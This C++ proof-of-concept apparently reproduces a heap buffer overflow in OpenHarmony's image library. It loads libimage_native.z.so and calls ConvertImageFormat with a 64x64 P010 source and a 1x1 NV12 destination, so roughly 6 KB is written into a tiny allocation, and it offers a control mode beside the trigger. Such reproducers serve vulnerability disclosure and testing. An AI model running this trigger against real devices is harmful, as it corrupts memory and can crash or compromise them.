/* Real-library client for ImageFormatConvert::ConvertImageFormat P010->NV12
 * destination dimension mismatch (heap buffer overflow write).
 *
 * Target: real libimage_native.z.so
 *   OHOS::Media::ImageFormatConvert::ConvertImageFormat(
 *       const ConvertDataInfo& src, DestConvertInfo& dest)
 *   source PixelFormat::YCBCR_P010 64x64 -> destination PixelFormat::NV12
 *
 * YUVConvert allocates dest.buffer from dest.width x dest.height (1x1 here,
 * ~2 bytes) but YuvP010ToYuv builds DestConvertParam from yuvDataInfo.yWidth/
 * yHeight (64x64) and swscale writes the full NV12 frame (6144 bytes) into
 * the tiny allocation.
 *
 *   ./client <lib> control  -> dest 64x64, returns 0
 *   ./client <lib> trigger  -> dest 1x1 with 64x64 P010 source
 */
#include <dlfcn.h>
#include <cstdint>
#include <cstdio>
#include <cstring>
#include <vector>

struct Size {
    int32_t width;
    int32_t height;
};

struct YUVDataInfo {
    Size imageSize;
    uint32_t yWidth;
    uint32_t yHeight;
    uint32_t uvWidth;
    uint32_t uvHeight;
    uint32_t yStride;
    uint32_t uStride;
    uint32_t vStride;
    uint32_t uvStride;
    uint32_t yOffset;
    uint32_t uOffset;
    uint32_t vOffset;
    uint32_t uvOffset;
};

struct ConvertDataInfo {
    uint8_t* buffer;
    size_t bufferSize;
    Size imageSize;
    int32_t pixelFormat;
    int32_t colorSpace;
    YUVDataInfo yuvDataInfo;
    uint32_t stride;
};

struct YUVConvertColorSpaceDetails {
    uint8_t srcRange;
    uint8_t dstRange;
    int32_t srcYuvConversion;
    int32_t dstYuvConversion;
};

struct DestConvertInfo {
    uint32_t width;
    uint32_t height;
    int32_t format;
    int32_t allocType;
    uint8_t* buffer;
    uint32_t bufferSize;
    uint32_t yStride;
    uint32_t uvStride;
    uint32_t yOffset;
    uint32_t uvOffset;
    void* context;
    YUVConvertColorSpaceDetails yuvConvertCSDetails;
};

using ConvertFn = uint32_t (*)(const ConvertDataInfo&, DestConvertInfo&);

static const char* kSym =
    "_ZN4OHOS5Media18ImageFormatConvert18ConvertImageFormatERKNS0_15ConvertDataInfoERNS0_15DestConvertInfoE";

int main(int argc, char **argv)
{
    if (argc < 3) {
        fprintf(stderr, "usage: %s <lib> <control|trigger>\n", argv[0]);
        return 2;
    }
    const bool control = (strcmp(argv[2], "control") == 0);
    void *h = dlopen(argv[1], RTLD_NOW | RTLD_LOCAL);
    if (h == nullptr) {
        fprintf(stderr, "[run] dlopen failed: %s\n", dlerror());
        return 2;
    }
    auto fn = reinterpret_cast<ConvertFn>(dlsym(h, kSym));
    if (fn == nullptr) {
        fprintf(stderr, "[run] dlsym failed: %s\n", dlerror());
        return 2;
    }

    const uint32_t sw = 64, sh = 64;
    std::vector<uint8_t> src(sw * sh * 3, 0x40); /* P010: 2 bytes/sample -> 12288 */
    ConvertDataInfo info = {};
    info.buffer = src.data();
    info.bufferSize = src.size();
    info.imageSize = { static_cast<int32_t>(sw), static_cast<int32_t>(sh) };
    info.pixelFormat = 11; /* PixelFormat::YCBCR_P010 */
    info.colorSpace = 2;   /* ColorSpace::SRGB */
    info.yuvDataInfo.imageSize = { static_cast<int32_t>(sw), static_cast<int32_t>(sh) };
    info.yuvDataInfo.yWidth = sw;
    info.yuvDataInfo.yHeight = sh;
    info.yuvDataInfo.uvWidth = (sw + 1) / 2;
    info.yuvDataInfo.uvHeight = (sh + 1) / 2;
    info.yuvDataInfo.yStride = sw;
    info.yuvDataInfo.uvStride = sw;
    info.yuvDataInfo.yOffset = 0;
    info.yuvDataInfo.uvOffset = sw * sh;

    DestConvertInfo dest = {};
    dest.width = control ? sw : 1;
    dest.height = control ? sh : 1;
    dest.format = 9; /* PixelFormat::NV12 */
    dest.allocType = 0;
    fprintf(stderr, "[run] %s ConvertImageFormat src=64x64 P010 dest=%ux%u NV12\n",
        control ? "control" : "trigger", dest.width, dest.height);
    fflush(stderr);
    uint32_t ret = fn(info, dest);
    fprintf(stderr, "[run] returned %u dest.buffer=%p dest.bufferSize=%u\n", ret,
        static_cast<void*>(dest.buffer), dest.bufferSize);
    fflush(stderr);
    return 0;
}
